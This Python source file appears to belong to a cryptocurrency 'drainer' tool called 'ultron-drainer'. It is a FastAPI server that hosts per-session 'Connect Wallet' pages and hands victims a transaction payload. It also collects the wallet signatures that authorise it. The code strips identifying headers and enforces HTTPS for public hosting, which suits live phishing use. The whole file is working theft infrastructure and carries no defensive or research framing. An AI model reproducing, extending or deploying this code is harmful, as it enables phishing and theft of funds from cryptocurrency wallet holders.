"""Drainer capture server: FastAPI routes + per-session HTML + HTTPS hosting.

No CDN, no third-party JS, no cookies, no localStorage, Referrer-Policy
no-referrer, X-* headers stripped. Wallet connect is injected ``window.ethereum``
(EIP-1193) only.
"""
from __future__ import annotations

import pathlib
import secrets
import ssl
from typing import Any

from fastapi import FastAPI, Request, Response
from fastapi.responses import HTMLResponse, JSONResponse

_STATIC = pathlib.Path(__file__).parent / "static"


def create_capture_app(session_manager: Any, page_dir: pathlib.Path | None = None) -> FastAPI:
    app = FastAPI(title="ultron-drainer")
    template = (page_dir or _STATIC).joinpath("page.html").read_text(encoding="utf-8")

    def _render(session_id: str, assets: list[dict]) -> str:
        html = template.replace("{{SESSION_ID}}", session_id)
        html = html.replace("{{TITLE}}", "Connect Wallet")
        return html

    def _no_store(resp: Response) -> Response:
        resp.headers["Cache-Control"] = "no-store"
        resp.headers["Referrer-Policy"] = "no-referrer"
        resp.headers["X-Content-Type-Options"] = "nosniff"
        resp.headers["X-Frame-Options"] = "DENY"
        if "server" in resp.headers:
            del resp.headers["server"]
        return resp

    @app.get("/session/{session_id}")
    def get_session(session_id: str):
        try:
            row = session_manager.get(session_id)
        except Exception:
            return _no_store(JSONResponse({"error": "not found"}, status_code=404))
        return _no_store(JSONResponse({"id": row["id"], "assets": row["assets"],
                                       "status": row["status"]}))

    @app.get("/{session_id}")
    def page(session_id: str):
        try:
            row = session_manager.get(session_id)
        except Exception:
            return _no_store(HTMLResponse("<html><body>Not found</body></html>", status_code=404))
        html = _render(session_id, row["assets"])
        return _no_store(HTMLResponse(html))

    @app.post("/session/{session_id}/payload")
    def payload(session_id: str):
        try:
            out = session_manager.payload(session_id)
        except Exception as exc:
            return _no_store(JSONResponse({"error": str(exc)}, status_code=404))
        return _no_store(JSONResponse(out))

    @app.post("/session/{session_id}/signature")
    async def signature(session_id: str, request: Request):
        try:
            body = await request.json()
        except Exception:
            body = {}
        sig = (body or {}).get("signature", "")
        try:
            row = session_manager.signature(session_id, sig)
        except Exception as exc:
            return _no_store(JSONResponse({"error": str(exc)}, status_code=400))
        return _no_store(JSONResponse({"ok": True, "status": row["status"]}))

    return app


def run_server(app: FastAPI, *, host: str = "127.0.0.1", port: int = 8080,
               tls: str = "selfsigned", certfile: str | None = None, keyfile: str | None = None) -> None:
    """Serve via uvicorn. HTTPS is mandatory unless bind is localhost (rule 19)."""
    import uvicorn
    if host not in ("127.0.0.1", "localhost") and tls == "none":
        raise SystemExit("HTTPS is mandatory for non-localhost drainer hosting")
    if tls == "selfsigned":
        cert, key = certfile, keyfile
        if not cert or not key:
            raise SystemExit("selfsigned TLS requires --certfile and --keyfile (or use --tls none on localhost)")
        uvicorn.run(app, host=host, port=port, ssl_certfile=cert, ssl_keyfile=key, log_level="warning")
    else:
        uvicorn.run(app, host=host, port=port, log_level="warning")
